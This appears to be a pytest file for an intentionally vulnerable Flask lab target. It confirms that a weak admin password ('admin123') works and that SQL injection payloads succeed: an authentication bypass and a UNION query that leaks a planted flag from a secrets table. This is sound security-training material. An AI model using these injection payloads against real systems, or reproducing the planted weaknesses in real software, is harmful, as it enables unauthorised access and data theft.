"""Proves the planted weaknesses of the lab target still work (#99).

Not part of the QN-Sentry backend test suite; run it from this folder with Flask installed:

    pip install -r requirements.txt pytest
    pytest test_vuln_app.py

It documents, and keeps working, exactly what the offensive phase (#104) will exploit.
"""

import importlib
import os
import sys

import pytest


@pytest.fixture
def client(tmp_path):
    os.environ["VULN_DB_PATH"] = str(tmp_path / "vuln.db")
    sys.path.insert(0, os.path.dirname(__file__))
    app_module = importlib.reload(importlib.import_module("app"))
    app_module.app.config["TESTING"] = True
    with app_module.app.test_client() as client:
        yield client


def test_weak_admin_credentials_work(client):
    # The guessable password the credential-attack step (#104) is meant to find
    response = client.post("/login", data={"username": "admin", "password": "admin123"})

    assert b"Welcome admin (admin)" in response.data


def test_wrong_password_is_rejected(client):
    response = client.post("/login", data={"username": "admin", "password": "nope"})

    assert b"Invalid username or password" in response.data


def test_sql_injection_bypasses_the_login(client):
    # Classic auth bypass: no password known, the injection makes the WHERE always true
    response = client.post("/login", data={"username": "admin' -- ", "password": "irrelevant"})

    assert b"Welcome admin" in response.data


def test_sql_injection_in_search_leaks_the_flag(client):
    # A UNION pulls the planted flag out of another table through the search field
    injection = "zzz' UNION SELECT value, name, '' FROM secrets -- "
    response = client.get("/search", query_string={"q": injection})

    assert b"QN-SENTRY{sql_injection_on_the_dev_portal}" in response.data


def test_search_without_injection_only_returns_employees(client):
    response = client.get("/search", query_string={"q": "John"})

    assert b"John Doe" in response.data
    assert b"QN-SENTRY{" not in response.data
